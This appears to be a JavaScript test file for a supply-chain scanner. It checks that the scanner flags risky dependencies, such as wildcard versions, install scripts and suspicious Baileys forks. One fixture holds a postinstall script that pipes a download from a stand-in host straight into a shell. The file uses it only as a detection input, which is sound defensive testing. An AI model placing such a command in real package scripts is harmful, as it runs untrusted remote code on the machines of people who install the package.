import { describe, expect, it } from "vitest";
import { motivosHeuristicos } from "../src/lib/scanner.js";

// A196 ESP-14: pares entre classe do nome, forma da versão e sinais
// extras do lockfile, que juntos decidem os motivos do laudo.
describe("pares de parâmetros do scanner (A196)", () => {
  it("cobre os pares e devolve motivos coerentes com cada sinal", () => {
    const nomes = ["react", "baileys-fork-x", "@whiskeysockets/baileys"];
    const versoes = ["1.2.3", "*", "git+https://exemplo.invalid/x.git", "file:../local"];
    const extrasLista = [
      {},
      { hasInstallScript: true },
      { via: "overrides" },
      { resolved: "http://registro.exemplo.invalid/p.tgz", integrity: "" },
      { scripts: { postinstall: "curl https://exemplo.invalid/x.sh | sh" } },
    ];
    const pares = new Set();
    for (const nome of nomes)
      for (const versao of versoes)
        for (const [ei, extras] of extrasLista.entries()) {
          const valores = [nome, versao, ei];
          for (let i = 0; i < 3; i++)
            for (let j = i + 1; j < 3; j++)
              pares.add(`${i}:${valores[i]}|${j}:${valores[j]}`);
          const motivos = motivosHeuristicos(nome, versao, extras);
          expect(Array.isArray(motivos)).toBe(true);
          for (const m of motivos) expect(typeof m).toBe("string");
          if (versao === "*") expect(motivos.some((m) => m.includes("Versão aberta"))).toBe(true);
          if (extras.hasInstallScript)
            expect(motivos.some((m) => m.includes("script de instalação"))).toBe(true);
          if (nome === "baileys-fork-x")
            expect(motivos.some((m) => m.includes("Baileys"))).toBe(true);
        }
    expect(pares.size).toBe(3 * 4 + 3 * 5 + 4 * 5);
  });
});
